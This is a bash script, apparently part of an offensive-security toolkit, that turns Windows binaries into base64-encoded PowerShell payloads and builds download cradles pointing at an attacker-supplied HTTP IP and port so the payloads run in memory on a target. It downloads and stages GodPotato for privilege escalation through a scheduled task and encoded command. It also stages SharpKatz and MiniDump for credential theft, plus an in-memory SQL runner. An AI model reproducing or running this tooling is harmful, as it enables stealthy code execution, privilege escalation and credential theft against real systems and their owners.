#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

create_import_module_reflection() {
    local target_dll=$1
    if [[ ! -f "$target_dll" ]]; then
        echo "Target DLL $target_dll does not exist."
        return 1
    fi
    if [[ -z "$http_ip" || -z "$http_port" ]]; then
        echo "HTTP IP or port is not specified."
        return 1
    fi
    local target_base64="$target_dll.b64"
    base64 -w0 "$target_dll" > "$target_base64"
    cp "$SCRIPTDIR/../ps1/import_module_reflection.ps1" import_module_reflection.ps1
    sed -E -i "s/\{http_ip\}/$http_ip/g; s/\{http_port\}/$http_port/g; s/\{target_dll\}/$target_base64/g" import_module_reflection.ps1
    generate_iwr_cradle import_module_reflection.ps1

}

# Run windows binaries via Powershell reflection
run_windows_reflection_powershell() {
    echo "Running Windows binaries via Powershell reflection"
    local payload_original_file=$1
    if [[ ! -f "$payload_original_file" ]]; then
        echo "Target binary $payload_original_file does not exist."
        return 1
    fi
    local payload_file="$payload_original_file.b64"
    gzip -c "$payload_original_file" | base64 -w0 > "$payload_file"
    local output_file=$(basename "$payload_original_file")
    local target_ps_file="reflection_windows_runner_$output_file.ps1"
    cp "$SCRIPTDIR/../ps1/reflection_windows_runner.ps1" "$target_ps_file"
    sed -E -i "s/\{http_ip\}/$http_ip/g" "$target_ps_file"
    sed -E -i "s/\{http_port\}/$http_port/g" "$target_ps_file"
    payload_file=$(escape_sed "$payload_file")
    sed -E -i "s/\{payload_file\}/$payload_file/g" "$target_ps_file"
    sed -E -i "s/\{payload_args\}/$payload_args/g" "$target_ps_file"
    output_cmd=$(generate_iwr_cradle "$target_ps_file")
    echo "$output_cmd"

}

encode_binary() {
    local binary_file=$1
    if [[ -z $binary_file ]]; then
        echo "Binary file must be specified."
        return 1
    fi
    local payload_output_ext=${binary_file##*.}
    encoded_payload_output=${binary_file%.$payload_output_ext}.txt
    gzip -c "$binary_file" | base64 -w0 > "$encoded_payload_output"
    echo "encoded payload: $encoded_payload_output"
}

create_powershell_assembly() {
    if [[ -z $payload_file ]]; then
        if [[ -z $target_build_dir ]]; then
            echo "target_build_dir is not set. Please build your application first"
            return 1
        fi
        unzip -o "$target_build_dir.zip"
        encode_binary "$payload_file"
    else
        echo "using payload_file $payload_file"
        encode_binary "$payload_file"
    fi
    local payload_file="$encoded_payload_output"
    binary_name=$(basename "$payload_file")
    binary_name="${binary_name%.*}"
    echo "Creating PowerShell assembly for $binary_name"
    local target_ps_file="run_assembly_$binary_name.ps1"
    echo "Creating PowerShell assembly for $encoded_payload_output"
    payload_file=$(escape_sed "$payload_file")
    cp $SCRIPTDIR/../ps1/run_assembly.ps1 "$target_ps_file"
    sed -i "s/{http_ip}/$http_ip/g" "$target_ps_file"
    sed -i "s/{http_port}/$http_port/g" "$target_ps_file"
    sed -i "s/{payload_file}/$payload_file/g" "$target_ps_file"
    sed -i -E "s/\{binary_name\}/$binary_name/g" "$target_ps_file"
    output_cmd=$(generate_iwr_cradle "$target_ps_file")
    echo "$output_cmd"

}

run_powershell_assembly_cmd() {
    if [[ -z $binary_name ]]; then
        echo "Binary name must be specified."
        return 1
    fi
    local assembly_args="$1"
    if [[ -z $assembly_args ]]; then
        echo "Invoke-InMemory-$binary_name"
    else
        echo "Invoke-InMemory-$binary_name -arguments '$assembly_args'"
    fi
}

perform_god_potato_powershell() {
    local god_potato_url="https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe"
    if [[ ! -f "god_potato.exe" ]]; then
        echo "Downloading GodPotato..." >> $trail_log
        wget "$god_potato_url" -O god_potato.exe >> $trail_log
    fi
    local binary_name
    payload_file="god_potato.exe"
    create_powershell_assembly
    local god_potato_binary_name=$binary_name
    local download_god_potato="$output_cmd"
    if [[ -z $cmd  ]]; then
        create_windows_scheduled_task_powershell
        echo "output_cmd: $output_cmd"
        cmd=$(encode_powershell "$output_cmd")
        echo "Encoded command: $cmd"
    fi
    echo "$download_god_potato"
    echo "Initialize-Assembly-$god_potato_binary_name"
    binary_name="$god_potato_binary_name"
    run_powershell_assembly_cmd "-cmd \"$cmd\" "
}

run_sharpkatz_powershell() {
    download_sharpkatz
    payload_file="$target_build_dir/$msbuild_project_name.exe"
    create_powershell_assembly
    echo "Initialize-Assembly-$binary_name"

}

run_minidump_powershell() {
    build_minidump
    local payload_file="$target_build_dir/MiniDump.exe"
    local command
    create_powershell_assembly
    command+="$output_cmd"
    command+="Initialize-Assembly-$binary_name;"
    command+="Invoke-InMemory-$binary_name;"
    echo "$command"
    output_cmd="$command"
}

run_sql_powershell() {
    download_sql_program
    local payload_file="$target_build_dir/SQL.exe"
    local command
    create_powershell_assembly
    command+="$output_cmd"
    command+="Initialize-Assembly-$binary_name;"
    command+="Invoke-InMemory-$binary_name;"
    echo "$command"
    output_cmd="$command"

}

get_sql_powershell_command() {
    local server="$1"
    local database="$2"
    local sql_cmd="$3"
    sql_cmd=$(minimize_script "$sql_cmd")
    sql_cmd=$(escape_double_quotes "$sql_cmd")
    sql_cmd=$(trim "$sql_cmd")
    echo "Invoke-InMemory-SQL -Arguments '$server $database \"$sql_cmd\"'"
}
